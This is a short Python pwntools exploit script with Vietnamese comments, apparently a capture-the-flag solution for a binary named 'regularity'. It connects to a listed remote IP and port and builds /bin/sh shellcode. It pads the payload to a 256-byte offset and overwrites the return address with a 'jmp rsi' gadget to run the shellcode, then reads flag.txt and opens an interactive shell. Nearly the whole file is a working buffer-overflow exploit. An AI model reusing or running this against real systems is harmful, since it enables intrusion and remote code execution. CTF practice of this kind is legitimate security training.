#!/usr/bin/env python3
from sys import argv
from pwn import *

exe = context.binary = ELF(args.EXE or 'regularity')

# context.log_level = "INFO"
context(terminal=['tmux', 'split-window', '-h'])

host = '154.57.164.70'
port = 32686

def start(argv=[], *a, **kw):
    if args.REMOTE:
        io = remote(host, port)
        if args.GDB:
            gdb.attach(io, gdbscript=gdbscript)
        return io
    else:
        if args.GDB:
            return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
        else:
            return process([exe.path] + argv, *a, **kw)

gdbscript = '''
'''.format(**locals())

io = start()

# 1. Tự động tìm gadget 'jmp rsi'
log.info("Đang tự động tìm gadget 'jmp rsi'...")
# next() lấy kết quả đầu tiên tìm thấy
jmp_rsi_gadget = next(exe.search(asm('jmp rsi')))
log.success(f"Tìm thấy 'jmp rsi' tại địa chỉ: {hex(jmp_rsi_gadget)}")

# 2. Tạo shellcode
shellcode = asm(shellcraft.sh())
log.info(f"Shellcode đã được tạo (dài {len(shellcode)} bytes)")

# 3. Xây dựng payload với offset ĐÚNG LÀ 256
offset_to_saved_rbp = 256
padding_size = offset_to_saved_rbp - len(shellcode)
payload = shellcode + b'A' * padding_size + p64(jmp_rsi_gadget)

log.info(f"Payload cuối cùng đã được xây dựng (dài {len(payload)} bytes).")

# 4. Gửi payload
io.send(payload)
log.success("Payload đã được gửi!")

io.clean()

io.sendline(b'cat flag.txt')
warning('Flag: ' + io.recv().decode('utf-8'))

io.interactive()